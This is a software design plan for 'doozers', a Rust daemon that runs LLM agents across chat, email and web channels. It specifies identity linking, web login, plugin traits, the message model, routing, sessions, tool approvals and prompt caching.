# Doozers - Plan

## 1. Overview

`doozers` is a long-running daemon. The core does orchestration only: identity, routing, sessions,
the agent loop, scheduling, policy, storage, and supervising plugins. Real work is done by
components of three kinds: providers, channels, and toolsets.

Each component kind is one Rust trait. A component is either built into the core (in-process) or a
plugin (out-of-process, gRPC). The core only ever talks to the trait, so it can't tell which it has.

```mermaid
flowchart LR
  subgraph core[doozers core]
    Identity --> Router --> Sessions --> AgentLoop
    Scheduler --> Sessions
    AgentLoop --> Store[(Store)]
    PluginHost
    Http[HTTP server]
    Admin[Admin service]
  end
  Channels[Channel trait] --> Identity
  AgentLoop --> Channels
  AgentLoop --> Providers[Provider trait]
  AgentLoop --> Toolsets[Toolset trait]
  PluginHost -. supervises .-> Plugins[doozers-channel-* / doozers-provider-*]
  PluginHost -. supervises .-> MCP[MCP servers]
  Plugins -. gRPC adapters .-> Channels & Providers
  MCP -. MCP client .-> Toolsets
  CLI[doozers CLI] --> Admin
  Browser --> Http
```

### 1.1 v1 scope

v1 is used by one person, the owner, who talks to agents on several channels. Sections describing
several users and group chats are the design for later; v1 builds this subset of them:

- Users: user records and their channel identities are stored in the database (sections 3.2 and
  11.4), not in `doozers.toml`. A user has an opaque id, a username, a role (`admin` or `member`), a
  state (`active` or `disabled`), a time zone, identities, and a default identity, which is where
  jobs and proactive messages go. v1's one user is the owner. A `doozers.toml` that has
  `[owner] identities = ["whatsapp:+15551234567", "email:me@example.com"]`, with optional `default`
  and `timezone`, has it imported once, at the first start, as an `admin` whose id stays `owner`;
  after that `[owner]` is ignored, with a warning at every start (section 11.2). A fresh install has
  no `[owner]`: `doozers admin login-link` creates the first admin. There is no pairing yet, and a
  user adds an identity by sending a link code from it (section 3.2). Messages from an identity no
  user has, and from a disabled user, are dropped and logged. Sender authenticity (section 3.3)
  still applies to every identity.
- Group chats: not supported. Channels report the conversation kind, and the core ignores group
  conversations: no turn, no reply, nothing stored.
- Web login: only the `doozers admin login-link` one-time URL and the trusted-proxy header.
- Tool approvals: answered by the user whose turn asked (for a job, the delivery user), whatever
  their role.
- Models: each agent uses the first model in `models`, with no fallback.
- Config: read at startup; changes need a restart, except agents created, edited, and removed in the
  web UI, which change the running configuration (section 8.7), remote toolsets, which are stored in
  the database and changed in the web UI while Doozers runs (section 7.10), and routes, which the
  web UI changes for the next message (section 6.1). Agent Markdown files are read per turn. v1
  keeps the provider and channel instances and the stdio toolsets in `doozers.toml`; the instances
  that launch no program move to the web UI later (section 11.2).

Deferred decisions, each with what v1 does meanwhile and when to revisit it, are in
`Docs/decisions/`: D28, D49, D57, D58, D63, D65, D66.

## 2. Parts of the system

| Part     | What it is                                       | Where it comes from                            |
| -------- | ------------------------------------------------ | ---------------------------------------------- |
| Channel  | A transport users talk through                   | Built-in, or a `doozers-channel-<name>` plugin |
| Provider | An LLM API client                                | Built-in, or a `doozers-provider-<name>` plugin |
| Toolset  | A set of tools and skills from one source        | Built-in (core tools), or an MCP server        |
| Agent    | A personality: config, soul, memory, permissions | Core only (config and storage)                 |
| User     | A person: identity links, role, profile          | Core only                                      |
| Plugin   | Packaging for an out-of-process component        | The core's plugin host                         |

Agents and users are not pluggable. A toolset is an MCP server (section 7.10); one server exposes
many tools from one process.

## 3. Users, roles, and identity

### 3.1 Users and roles

- The operator writes the startup settings and the programs Doozers runs in `doozers.toml`.
  Credentials are in the secret store, set in the web UI (section 7.7). Users, agents, routes, and
  the rest are managed by Doozers and changed by admins in the web UI (section 11.2).
- Every person who talks to an agent is a user, with exactly one role. An admin adds users in the
  web UI. A user is a row of the `users` table (section 11.4).
- There are two roles. All admins are equal; a role is changed by an admin, and no role is
  configured.

  | Role     | Agents         | Tools                | Manages Doozers                                      |
  | -------- | -------------- | -------------------- | ---------------------------------------------------- |
  | `admin`  | global and own | all the agent allows | yes: the admin pages, shared memories, SSH key admin |
  | `member` | global and own | all the agent allows | no                                                   |

  "Manages Doozers" means the web admin pages (status, plugins, agents, routes, MCP servers,
  workspaces, all users' SSH keys, known SSH hosts) and the admin RPCs behind them, writing shared
  memories (section 6.7), and the group conversations' memories. Per-user allowlists of agents and
  tools are later work.
- A user is an admin only while their role is `admin` and their state is `active`. Every check asks
  the current users, so a demotion or a disabling applies to the next request or turn. Nothing
  decides privilege by comparing a user id to `owner`; that id only marks the data of the user
  `[owner]` was imported as (and the first admin of a fresh install), such as the config jobs that
  run as that user until they become runtime jobs.
- The last active admin can't be removed, disabled, or demoted. The store refuses it in the
  transaction of the change, so concurrent changes can't leave none.
- An agent is global or a user's. A global agent is for every user, and only admins create and
  change it. A user agent has an `owner` in `agent.toml`: only its owner uses it, and its owner
  creates, edits, and removes it in the web UI. Admins list and edit every agent, change an agent's
  owner, disable it (`disabled = true`: no chats, no routed messages, no jobs, files and memories
  kept), and remove any agent, but they use an agent only if it is global or theirs. Agent ids share
  one namespace across the install. Per-user data: identity links, profile, per-agent memory,
  sessions.

A tool call is allowed only if the agent's allowlist allows it. Every turn has exactly one requester
(section 6.3).

### 3.2 Identity links

An identity is (namespace, native identifier), e.g. `whatsapp:+15551234567`, `email:me@example.com`,
or `irc:libera.chat:account:stephen`. The namespace is reported by the channel in its
`ConfigureResponse` (section 8.2), not taken from the instance name, so instances in one namespace
share identities: an address declared once covers every mailbox. The core accepts only a namespace
that starts with the channel component's own name (`irc:` from `doozers-channel-irc`), so a plugin
can't claim another channel's identities.

A channel may report other ids for the same sender in `InboundMessage.sender_aliases`; WhatsApp
reports both the phone number and the LID, since group participants usually appear only by LID
([Baileys JIDs](https://baileys.wiki/concepts/jids)); when it can't learn the number, the LID is the
identity. The core keys on the canonical id (`sender`) and treats a message as from a known identity
if the sender or any alias matches.

Identity links map identities to users and live in SQLite, in `user_identities`, beside the users in
`users` (section 11.4). A link records when and how it was verified: `link` (the user sent a link
code from the identity), `admin` (an admin or the operator set it, such as a proxy login identity or
the `web:<id>` identity a login link signs in as), or `imported` (it was in `[owner]`, section 1.1).
The router resolves the sender, or an alias, to a user through a snapshot of the stored identities
that every change replaces, so a change applies to the next message with no restart. The turn's
requester is that user, and a message from a disabled user is dropped. Identities are compared as
the joined `<namespace>:<native id>` string, exactly except for the domain of an `email` identity.
(Pairing below is still design: D49.)

Messages from identities with no link never reach an agent. What happens instead is a per-instance
`unknown_senders` policy:

| Policy              | Behavior                                                                  |
| ------------------- | ------------------------------------------------------------------------- |
| `pairing` (default) | Reply once with a one-time pairing code, valid for 1 hour                 |
| `disabled`          | Drop silently (logged)                                                    |
| `open`              | Create a user (role `member`) and link the identity |

A channel instance a user owns (section 7.2) accepts only its owner's identities, and it has no
`unknown_senders` policy and no pairing. A message from anyone else, another user's identity or no
one's, is dropped and logged, and the sender gets no answer. `/link` still works there, so the owner
can link an identity to a channel that has none of theirs yet. Only the owner's link code works
there: a code of another user, sent through someone else's channel, is a wrong code.

An identity linked through a user's own channel counts on that channel only. The owner picks how the
channel decides who a sender is (an IRC server of their own, a mailbox they can write into), so such
an identity is not one of the user's identities and is never shared. It is stored with the channel
instance, it acts as the owner there and nowhere else, the owner's shared identities work there too,
and it is deleted with the channel or the user. So a member can't claim another person's identity on
a channel the admin runs, and can still use a network only they use.

Pairing: an admin approves a code with `doozers pair approve <code> --user <user>` or on the web
admin pages, linking the identity to an existing user. `--new-user <user> [--role <role>]` instead
creates the user (default role `member`) and links to it. `doozers pair deny <code>` rejects it.
Further messages from the same identity while a code is valid don't produce new codes.

Linking: a signed-in user asks for a code for a channel namespace on a web page, and sends
`/link <code>` from the identity within 10 minutes. The router lets that one message through from a
sender with no user, after the sender-authenticity check and in a direct conversation only. The core
answers it on the channel, and it never reaches an agent or makes a session. The namespace must be
one a running channel reports. An identity that is a user's already can't be linked again: it moves
only after its user removes it.

Codes (pairing and `/link`):

- 8 characters from the base32 alphabet (40 bits), stored only as salted hashes.
- At most 3 pending pairing codes per channel instance; at most one new code per sender every 10
  minutes.
- A sender gets 5 wrong attempts and is then locked out for an hour. A `/link` code survives 20
  wrong attempts from anyone, since a wrong code can't be told apart from a guess at any pending
  code of its channel, and 5 would let a stranger cancel everyone's codes. The limit of a pairing
  code is still design.

Core commands (`/new`, `/stop`, `/link`, approval replies) are handled by the core and never reach
an agent. They're recognized after routing, before the agent, since they act on the routed session,
except `/link`, which acts on no session and is recognized before the sender is resolved.

### 3.3 Sender authenticity

A channel reports a sender only as an identity it has verified. `InboundMessage` carries
`sender_authenticated`; the core drops unauthenticated messages (logged) before the unknown-sender
policy runs, so a forged sender can't even request a pairing code.

Channels also drop messages that must never start a turn: echoes of the agent's own messages
(WhatsApp delivers copies of messages sent from the linked account) and automated mail
(`Auto-Submitted` other than `no`, `Precedence: bulk` or `list`, `List-Id`). Outbound mail carries
`Auto-Submitted`, per RFC 3834, so other robots don't answer it: `auto-replied` on replies,
`auto-generated` on proactive sends (jobs, reminders), which answer nothing.

| Channel  | Native identifier          | Verified by                                                     |
| -------- | -------------------------- | --------------------------------------------------------------- |
| Email    | `From:` address            | The topmost `Authentication-Results` header, and only if it carries the configured `authserv-id`, with `dmarc=pass`, or `dkim=pass` aligned with the `From:` domain |
| IRC      | `account:<name>`           | IRCv3 `account-tag` (services account)                          |
| IRC      | `mask:<nick>!<user>@<host>` | Opt-in per instance, for networks without account tags         |
| WhatsApp | Phone number; LID as an alias | The WhatsApp protocol                                        |
| Discord  | User id                    | The bot's authenticated Gateway connection                      |
| Web      | Login (section 3.4)        | The web login                                                   |

### 3.4 Web login

- Web sessions: a session cookie (`HttpOnly`, `SameSite=Lax`, `Secure` when served over HTTPS).
  Sessions live in SQLite, expire after 30 days, and record how they signed in. Every sign-in makes
  a new session and ends the browser's old one. The login code a channel delivers is dropped.
- Passwords: a user name and password, the only choice on an insecure origin. Passwords are Argon2id
  hashes (OWASP parameters: 19 MiB, 2 iterations, 1 lane) in the `user_passwords` table, hashed on a
  blocking thread with a cap on how many run at once. A new one has 15 to 128 characters and no
  composition rules (NIST SP 800-63B-4). Wrong passwords are rate-limited per user name and per
  client address, and the page answers the same way, with the same work, whether or not the user
  name exists. Pages with a password form warn when they are plain HTTP on a non-loopback address. A
  user sets a password on the page an invite or recovery link leads to.
- Trusted proxy header (Tailscale, oauth2-proxy, Authelia): the header value is treated as a native
  identifier on the web channel instance and linked to a user like any other identity. The header is
  honored only on a dedicated listener the core creates for the proxy: a Unix socket
  (`run/proxy.sock`, mode 0600) or a TCP listener that also requires a shared-secret header the
  proxy adds. Never by source address: any local process, including network-enabled plugins, can
  connect from loopback.
- Invite and recovery links: a one-time URL (`/invite/<token>` for an invite, `/recover/<token>` for
  a recovery link) that signs a browser in and then offers to add a sign-in method. An `invite` sets
  up a new user and a `recovery` link gets a user who lost every method back in, without removing
  any. Both last 72 hours and work once. They live in the `user_invites` table by the hash of a
  256-bit token, so they survive a restart. Opening the URL shows a button; the button's POST spends
  the link, so link previews can't. Every sign-in POST carries a nonce that matches a cookie the
  browser got with the form (login CSRF).
- Bootstrap: `doozers admin login-link [--user <id>]` prints a link, for the first login before any
  other method exists: a recovery link for a user who exists, and an invite for the first admin it
  creates. On a fresh install, with no users, it creates the first admin, whose id is `owner` and
  username `admin`. With exactly one user the link is that user's, so a single-user install runs it
  with no arguments; with several it needs `--user`. It prints whose link it is, and gives that user
  the identity `web:<id>`, the one a link sign-in sends as, if they lack it.
- Passkeys (WebAuthn, `webauthn-rs`): offered when the page is on a secure origin (HTTPS, or
  `localhost`) and the web channel has a `public_url`, whose host is the relying party id. A user
  adds one on the page an invite or recovery link leads to, with "Add a passkey" (discoverable, so
  no username is needed to sign in) or "Add a non-resident key" (for a hardware key with few slots).
  User verification is required for both. They live in the `user_passkeys` table. The login page
  starts a conditional request on load, so a browser can offer a discoverable passkey in the
  username field, and has a "Sign in with a passkey" button; a username asks the server for that
  user's passkeys, and a name that has none gets made-up credential ids, so the answer doesn't say
  who exists. Passwords fold behind "Use a password instead" where passkeys are offered.
- OpenID Connect: admins add identity providers (`oidc_providers`: issuer, client id, the name of
  the client secret in the secret store, scopes), whose endpoints and keys come from the issuer's
  discovery document. A sign-in is the authorization code flow with PKCE (S256), `state`, and
  `nonce`, at `<public_url>/auth/oidc/<id>/callback`; the ID token's signature (RSA, ECDSA, or
  EdDSA, never HMAC or `none`), `iss`, `aud`, `exp`, and `nonce` are checked. The flow is bound to
  the browser by a cookie and used once. An account (`user_oidc_connections`) is its issuer and
  subject, never an email address, and a user connects one on the page an invite or recovery link
  leads to. No sign-in creates a user; an unconnected account is refused. The login and setup pages
  list every enabled provider.

## 4. Components and traits

### 4.1 One trait, two backings

For each kind there is:

1. The trait, used by the core.
2. Native implementations compiled into the core, behind Cargo features.
3. An adapter in the core that implements the trait for an out-of-process component: `Remote*`
   adapters over gRPC for providers and channels, and an MCP client adapter for toolsets (section
   7.10).
4. A plugin SDK (`doozers-plugin-sdk`) that serves a channel, environment, or provider
   implementation as a plugin binary.

v1 doesn't promise that one component can ship either built-in or as a plugin; each component is one
or the other. Both v1 providers are built in, and Ollama uses the OpenAI-compatible client. A
`[provider.<name>]` table whose component isn't built in defines a provider plugin instead: the core
adapts it to the `Provider` trait (`RemoteProvider`), and its instances are kept and run like those
of any provider (sections 7.2, 8.4, and 11.2).

### 4.2 v1 packaging

| Component                             | Packaging                              | Reason                                 |
| ------------------------------------- | -------------------------------------- | -------------------------------------- |
| OpenAI-compatible provider            | Built-in, feature `provider-openai`    | Plain HTTP client                      |
| Anthropic provider                    | Built-in, feature `provider-anthropic` | Plain HTTP client                      |
| Web channel                           | Built-in, feature `channel-web`        | Shares the core HTTP server            |
| Core tools (memory, skills, schedule) | Built-in                               | Operate on core state                  |
| IRC channel                           | `doozers-channel-irc`                  | Long-lived connection, crash isolation |
| Email channel                         | `doozers-channel-email`                | Long-lived connection, protocol libs   |
| WhatsApp channel                      | `doozers-channel-whatsapp`             | Protocol library, crash isolation      |
| Discord channel                       | `doozers-channel-discord`              | Long-lived connection, crash isolation |
| Toolsets                              | MCP servers, one per instance          | Any MCP server works unchanged         |
| Other providers                       | `doozers-provider-<component>`         | A model API with no built-in client    |

Built-in components run unsandboxed in the core process. Sandboxing applies to plugins only.

### 4.3 Types

Traits use hand-written domain types from the `doozers-types` crate. `prost`-generated types appear
only in `doozers-proto`, the `Remote*` adapters, and the plugin SDK, which convert at the gRPC
boundary by moving fields rather than cloning.

Traits are used as `dyn` objects, so async methods go through `#[async_trait]` (one boxed future per
call).

Public enums in `doozers-types` and the SDK (`Block`, `CompletionEvent`, `ChannelEvent`,
`ToolCallEvent`, ...) are `#[non_exhaustive]`, so adding a variant isn't a breaking change for
third-party plugin code.

### 4.4 Trait shapes

```rust
#[async_trait]
pub trait Provider: Send + Sync {
    async fn list_models(&self) -> Result<Vec<ModelInfo>>;
    /// Always streams; callers that want a whole response collect the stream.
    async fn complete(&self, req: CompletionRequest)
        -> Result<BoxStream<'static, Result<CompletionEvent>>>;
}

pub struct CompletionRequest {
    pub model: String,
    pub system: Vec<Block>,
    pub messages: Vec<Message>,
    pub tools: Vec<ToolSpec>, // names already prefixed (section 6.5)
    pub params: GenerationParams,
}

pub enum CompletionEvent {
    BlockStart { index: u32, kind: BlockKind, tool: Option<(String, String)> }, // tool_use id, name
    TextDelta { index: u32, text: String },
    ToolInputDelta { index: u32, partial_json: String },
    ReasoningDelta { index: u32, text: String },
    BlockStop { index: u32, block: Block }, // the complete block, including any Opaque data
    Usage(Usage),
    Stop(StopReason), // EndTurn, ToolUse, MaxTokens, Refusal
}

#[async_trait]
pub trait Channel: Send + Sync {
    fn info(&self) -> &ChannelInfo; // identity namespace, output mode (deltas/blocks), can_initiate
    /// Inbound events: messages and status changes (section 8.5). Every event must be acked once
    /// the core has stored it.
    async fn events(&self) -> Result<BoxStream<'static, Result<ChannelEvent>>>;
    async fn ack(&self, event: &EventId) -> Result<()>;
    async fn send(&self, msg: OutboundMessage) -> Result<MessageId>; // always a whole message
    /// Live output (section 6.9), only on `deltas` channels: one writer per assistant text block,
    /// fed with the model's text deltas, and optionally one per tool call, given its result.
    fn deltas(&self) -> Option<&dyn DeltaSink> { None }
}

#[async_trait]
pub trait Toolset: Send + Sync {
    async fn list_tools(&self) -> Result<Vec<ToolSpec>>; // bare names
    /// Present only for toolsets whose tool list changes at runtime (MCP).
    fn tool_changes(&self) -> Option<BoxStream<'static, Vec<ToolSpec>>> { None }
    async fn list_skills(&self) -> Result<Vec<SkillSummary>>;
    async fn get_skill(&self, name: &str) -> Result<Skill>;
    /// `call.media` carries media the model referenced (section 5).
    async fn call(&self, call: ToolCall, ctx: CallContext) -> Result<ToolCallHandle>;
}

pub struct ToolCallHandle {
    pub events: BoxStream<'static, Result<ToolCallEvent>>, // Progress, ApprovalRequest, Result
    pub answers: mpsc::Sender<ApprovalAnswer>,
}
```

Attachments appear in these types as `MediaRef`, an id in the core's blob store. Moving bytes to and
from plugins is the `Remote*` adapter's job (section 8.3); traits never see it.

Configuration and lifecycle are not on these traits. Built-ins are constructed from config; plugins
get the base service (section 8.2).

### 4.5 How the parts interact

One inbound message, end to end. A scheduled job enters at the session step instead of the channel.

```mermaid
sequenceDiagram
  participant Ch as Channel
  participant Id as Identity
  participant Rt as Router
  participant Ss as Session
  participant Ag as Agent loop
  participant Pv as Provider
  participant Ts as Toolset
  Ch->>Id: ChannelEvent (native sender, conversation, message)
  Id->>Id: insert into inbox, ack to channel
  Id->>Rt: resolved user, or pairing flow
  Rt->>Ss: (agent, session key)
  Ss->>Ag: run turn (or queue, if one is running)
  Ag->>Pv: complete(system, history, tools)
  Pv-->>Ag: stream: text, tool_use
  Ag->>Ts: call(tool_use), after policy and approval
  Ts-->>Ag: progress..., result
  Ag->>Pv: complete(history + tool_result)
  Pv-->>Ag: stream: final text
  Ag->>Ch: send (deltas or blocks)
```

## 5. Message model

Doozers has its own content-block model, patterned on Anthropic's. Each provider implementation
translates it to and from its wire format; the core never sees wire formats.

```rust
pub struct Message { pub role: Role, pub content: Vec<Block>, pub meta: MessageMeta }
pub enum Role { User, Assistant } // the system prompt is assembled per turn, never stored

pub enum Block {
    Text { text: String },
    Image { media: MediaRef },
    Audio { media: MediaRef },
    Document { media: MediaRef, name: Option<String> },
    ToolUse { id: String, name: String, input: serde_json::Value },
    ToolResult { tool_use_id: String, content: Vec<Block>, is_error: bool },
    Reasoning { text: Option<String>, opaque: Option<Opaque> },
    /// A provider-private block (server-side tool blocks, citations) that must be sent back
    /// unchanged. The core stores it and never interprets it.
    Opaque(Opaque),
}

/// Provider data the core stores but never interprets, e.g. Anthropic thinking signatures.
pub struct Opaque { pub api: String, pub data: serde_json::Value }

pub struct MessageMeta {
    pub provider: Option<String>, // assistant messages only
    pub model: Option<String>,    // assistant messages only
    pub usage: Option<Usage>,
    pub at: Timestamp,
    pub sender: Option<UserId>,
}
```

Why not Chat Completions as the canonical model: Anthropic requires thinking blocks (with
signatures) from the latest assistant turn to be sent back unchanged during a tool-use loop, and
tool results may contain images. Chat Completions can hold neither. The OpenAI-compatible provider
moves tool-result images into a following `user` message.

Rules:

- `Opaque` data is sent only to a provider of the same API family. After a fallback to a different
  family (section 6.10) it's dropped from the history sent; the stored transcript keeps it. How
  `Opaque` is matched and when fallback happens: _Deferred, D63_.
- Each inbound message is stored as its own `User` message with its own `MessageMeta`. Provider
  adapters merge consecutive `User` messages when an API requires alternating roles.
- In group sessions, the core renders `MessageMeta.sender` as a prefix on user text
  (`[alice] hello`) for every provider. Anthropic has no speaker field, and one rule keeps
  transcripts provider-independent.
- Channels never see model messages. They exchange their own types, which the core converts:

  ```rust
  pub struct InboundMessage {
      pub conversation: ConversationRef, pub sender: NativeId, pub sender_authenticated: bool,
      pub text: String, pub attachments: Vec<MediaRef>, pub message_id: Option<MessageId>,
      pub reply_to: Option<MessageId>,
  }
  pub struct OutboundMessage {
      pub target: SendTarget, // Conversation(ConversationId) or Recipient(NativeId), section 8.5
      pub markdown: String,   // CommonMark
      pub attachments: Vec<MediaRef>, pub reply_to: Option<MessageId>,
  }
  ```

  An `InboundMessage` becomes a `User` message (`Text` plus `Image`/`Audio`/`Document` blocks). An
  assistant turn's `Text` blocks become `OutboundMessage`s.

Media:

- Each attachment is shown to the model with a reference, e.g. `[media:a3f9 voice.ogg audio/ogg]`.
- A tool input may refer to an attachment as `{"$media": "a3f9"}`. Before the call, the core hands
  the file to the MCP server (section 7.10).
- The core tool `send_attachment(media, caption?)` sends a stored attachment, or media a tool
  returned, to the current conversation.
- Providers declare the media types they accept. Anything else reaches the model only as its text
  reference, so an unsupported type can't make every later request fail.

## 6. Agent runtime

### 6.1 Routing

Ordered rules, first match wins. A rule matches any of channel instance, conversation kind
(`direct`/`group`), user, and conversation id, and names an agent. Most setups are one rule per
channel instance. Routes are managed by Doozers: they're stored in the database and edited in the
web UI (admin pages, section 8.7), not in `doozers.toml`. A route has the optional keys `channel`
(an instance name), `kind`, and `conversation`, and the required `agent`. A route that sets no key
matches every conversation.

```text
1. channel irc-libera, conversation #giles  ->  jeeves
2. channel whatsapp                          ->  jeeves
```

The web UI lists the routes in order and adds, edits, removes, and moves them; a change applies to
the next inbound message, with no restart. Each change is validated like configuration: the channel
instance and the agent must exist and the agent must be global (a route is global, so it may not
name a user's agent), and a route that no message could ever reach is refused, either because an
earlier route matches everything it does (a duplicate is the same case) or because the change would
put a route before one it would hide. Refusing was chosen over a warning because such a route is
nearly always a mistake, and moving routes one place at a time always passes through valid lists. A
route that stopped working anyway, say because its agent directory was deleted, or one imported from
`doozers.toml` (which never checked), is kept and flagged on the page and in the log at startup. A
web chat started with a chosen agent goes to that agent ahead of every route (section 8.7). Only the
agent's owner reaches a user agent, from a web chat or any other way: the router drops another
user's message to it, and a turn for another requester fails.

A channel instance a user owns (section 7.2) has a route list of its own, which its owner edits on
the channel's page: each route names a global agent or one of the owner's, and the same checks apply
among the channel's routes. The two lists never mix. A route with no `channel` serves the global
channels only, so a global route never matches a user's channel, and an admin's route can't name
one. The router's session key calls a user's channel `<owner>:<name>`, so a user's `libera` and the
global `libera` have sessions of their own. Removing the channel, or the user, deletes its routes.

Transition: `doozers.toml` used to hold the routes as `[[routes]]`. The first start that finds no
import recorded in the database imports them, in order, after the same checks (an invalid rule stops
startup, naming its key), and records that it did. After that `doozers.toml`'s `[[routes]]` are
never read again, not even if every route is later deleted; Doozers warns at every start while the
file still has them.

In-message addressing (`@name`) is not in v1.

### 6.2 Sessions

Every conversation is its own session, DMs included. The session key is (agent, channel instance,
conversation id): each WhatsApp chat, email thread, IRC query, and web chat has its own history.

- Knowledge crosses channels through memory, not history: the user's core memories are loaded in
  every one of their DM sessions, `memory_recall` finds their other memories, and `memory_search`
  covers their transcripts on all channels.
- A turn replies into its own session's conversation.
- Jobs with `session = "dm"` run in the job's DM: the conversation a runtime job was scheduled in,
  else the DM on the delivery user's default identity (section 6.11).
- `/new` ends the current session and starts a fresh one for later messages. The old session stays
  in SQLite.
- Optional idle reset per agent does the same automatically after a quiet period.

### 6.3 Turns

- At most one turn runs per session.
- Every turn has exactly one requester: the sender of the message that started it, or the creator of
  a runtime job. Config jobs (`agent.toml`) have no requester. The requester decides which tools are
  allowed (section 6.4) and who may answer approvals.
- Inbound messages are rows in the `inbox` table (section 11.4) from the moment they are acked. A
  message that arrives while a turn runs stays `queued` there, so a restart loses nothing. Messages
  from someone other than the requester never join that turn; they start their own turn later.
  Consecutive messages from one person may form one turn. Job prompts never merge into user
  messages.
- New messages from the requester during a turn follow the agent's `busy_mode`:
  - `steer` (default): at each tool-batch boundary, the requester's new messages are appended as
    separate `User` messages after the tool results, so the model sees them mid-turn. Calls in the
    batch that haven't started get the synthetic result "Skipped to read a new message".
  - `queue`: they wait in the inbox and start the next turn.
- `/stop` cancels the running turn. The cancellation reaches plugins and MCP servers, and every
  unanswered `ToolUse` gets the result `cancelled`.
- Each turn is a loop: call the provider, run requested tools, repeat until the model stops without
  asking for a tool or the turn hits its iteration cap.
- Iteration caps: interactive turns have none by default (`/stop` is the brake); job turns stop at
  25. Agents can set `max_iterations` (interactive) and `max_iterations_jobs`. When a cap is hit,
  unanswered calls get the result `iteration limit`, and the core makes one last request with no
  tools offered, so the model tells the user where it stopped. A turn never stops silently.
- Tool calls run in the order the model gave them. Consecutive parallel-safe calls run together, up
  to 8 at once; any other call is a barrier that waits for everything before it and runs alone.
  Parallel-safe means the read-only core tools (`memory_recall`, `memory_search`, `load_skill`) and
  every tool of a toolset instance marked `parallel = true` (section 7.10).
- Every tool call has a deadline, configurable per toolset instance. When the core drops a call, the
  gRPC cancellation reaches the plugin.

Transcript invariant: every `ToolUse` has a `ToolResult`, because every provider rejects a history
that breaks this.

- An assistant message with N `ToolUse` blocks is stored together with N result slots, in one
  transaction.
- A slot is filled by the tool's result. If the turn ends any other way, the slot gets a synthetic
  error result: `cancelled`, `denied`, `skipped`, `iteration limit`, `interrupted`, or `truncated`
  (a `ToolUse` cut off by `Stop(MaxTokens)`).
- At startup the core fills every empty slot with `interrupted`, marks the inbox rows of turns that
  were running as `unknown`, and tells each requester "Interrupted by a restart; resend if needed."
  Nothing is replayed, so a tool with side effects never runs twice.

### 6.4 Tool policy and approvals

A tool may run only if the agent's allowlist allows it: globs over prefixed tool names, e.g.
`["github__*", "memory*"]`. Neither role (section 3.1) narrows the allowlist; per-user allowlists
are later work, and when they come, runtime jobs run with their creator's, so `schedule` can't be
used to reach tools the creator may not call. Config jobs, set up by an admin with the agent rather
than by a requester, use the agent's allowlist alone.

The tools offered to the model are fixed for the session, so the cached prompt prefix stays valid
(section 6.7): the session's tools are the agent's allowlist.

The session keeps its tool list even when a toolset's tools change: a toolset that goes down
(section 7.6) or drops a tool on `list_changed` (section 7.9) leaves the list as it was. A call to a
tool that is no longer served gets the error result "tool unavailable". New sessions get the current
list.

Approval: an agent's `ask` globs list tools that need approval before each call (empty by default).
An MCP server may also ask mid-call through elicitation (section 7.10); the core handles it the same
way.

- Who answers: the user whose message started the turn; for a job with `ask_to = "deliver_to"`, the
  delivery user. A role grants no right to answer someone else's approval.
- Unattended runs (jobs): a tool matching `ask` returns "denied (unattended)", unless the job sets
  `ask_to = "deliver_to"`; then the delivery user is asked.
- How: the core sends a prompt with a short code, e.g. "Allow `shell__exec` (`rm -rf ./build`)?
  Reply `yes 4821` or `no 4821`." `yes! 4821` also allows that tool for the rest of the session. The
  web channel shows buttons instead. Approval replies are consumed by the core, not queued as
  messages.
- The tool input in the prompt can't change what the prompt says: it's shown in a code span or fence
  longer than its longest run of backticks, with control characters and line breaks escaped. Long
  input is cut, with its size and a SHA-256 prefix shown.
- Denied: the tool receives an error result saying it was denied.
- Waiting: a pending approval waits in memory, the same way for `ask` approvals and for MCP
  elicitation. It expires after the agent's `approval_timeout` (default 10 minutes) and is then
  denied; an expired prompt can't be answered, so the user asks again. A restart denies every
  pending approval (the startup recovery in section 6.3 fills its slot with `interrupted`).
- A new message from the requesting user that isn't an approval reply denies the pending request.
  The tool result reads "Not approved. The user said: ...", and the turn continues with that message
  visible to the model. Messages from other people wait in the inbox for their own turns.

### 6.5 Tool names

- Plugin tools are always `<instance>__<tool>`. The plugin reports bare names; the core adds the
  prefix.
- The instance name is the prefix: a toolset named `github` gives `github__create_issue`. For
  channel and provider plugins it defaults to the plugin's `<name>`; config can define several
  instances of one plugin with their own names (`irc-libera`, `irc-oftc`).
- Instance names match `[a-zA-Z0-9-]+`, so they never contain `__`. A prefixed name longer than 64
  characters is rejected when the tool list is loaded.
- Core tools (`memory_add`, `memory_edit`, `memory_forget`, `memory_recall`, `memory_search`,
  `load_skill`, `schedule`, `send_attachment`) use bare, reserved names. They can't collide with
  plugin tools.
- A user's toolset instance gives `my_<instance>__<tool>`, and only the owner's agents are offered
  it. A tool name is split at the first `__`, and a `_` in the part before it marks a user's
  instance, because instance names never contain one: a global instance named `my` gives `my__x`,
  and a user's instance named `x` gives `my_x__y`. Skills of a user's instance are named
  `my_<instance>__<skill>`. Two users' instances of the same name give the same tool name, and each
  agent is offered only its owner's.
- Tools and skills are always listed in sorted order, so the prompt prefix is stable for caching.

### 6.6 Skills

The Agent Skills format: a directory with `SKILL.md` (YAML front-matter `name` and `description`, a
Markdown body) and optional resource files.

- Sources: skill directories a toolset instance lists (section 7.10), `<root>/skills/`, and
  `agents/<agent>/skills/`.
- Plugin skills are named `<instance>__<skill>` like tools. Local skills are bare; an agent's skill
  overrides a global one with the same name.
- Each skill's name and description go into the system prompt. The model loads the body with the
  core tool `load_skill(name)`.
- Scripts a skill references are never run by the core; they work only through an execution tool
  plugin. Plugins never read `DOOZERS_HOME`; when a call needs a skill's files, the core hands them
  over like any other media (section 7.10).

### 6.7 Prompt and memory

The prompt is laid out so provider prompt caching hits on almost every turn. Anthropic caches the
prefix in the order tools, then system, then messages, and a change at one level invalidates
everything after it
([Anthropic prompt caching](https://docs.anthropic.com/en/docs/build-with-claude/prompt-caching)).

- Tools: fixed for the session and sorted (sections 6.4, 6.5).
- `system`, assembled at session start and again after compaction (section 6.8), never per turn:
  1. `SOUL.md`
  2. Skill names and descriptions
  3. The memory snapshot: the core memories visible in the session, each with its id (below). Shared
     memories come first, then the session's own: a user's in a DM, the group's in a group. In a DM,
     the user's `USER.md` follows. Participants' `USER.md` and private memories are never loaded in
     a group, so the agent can't repeat them to others there.
- Messages: each stored user message carries a prefix with the time it was sent, in the user's time
  zone (DM) or the default time zone of `doozers.toml` (group), next to the `[sender]` prefix in
  groups. The current time never goes in `system`.
- The Anthropic provider uses automatic caching plus one breakpoint at the end of `system`, with a
  1-hour cache TTL for human-paced sessions and 5 minutes for job runs.
- A snapshot test of the rendered `system` and tool list catches changes to the prefix (section
  14.1), and `doozers usage` shows the cache hit rate (section 11.7).

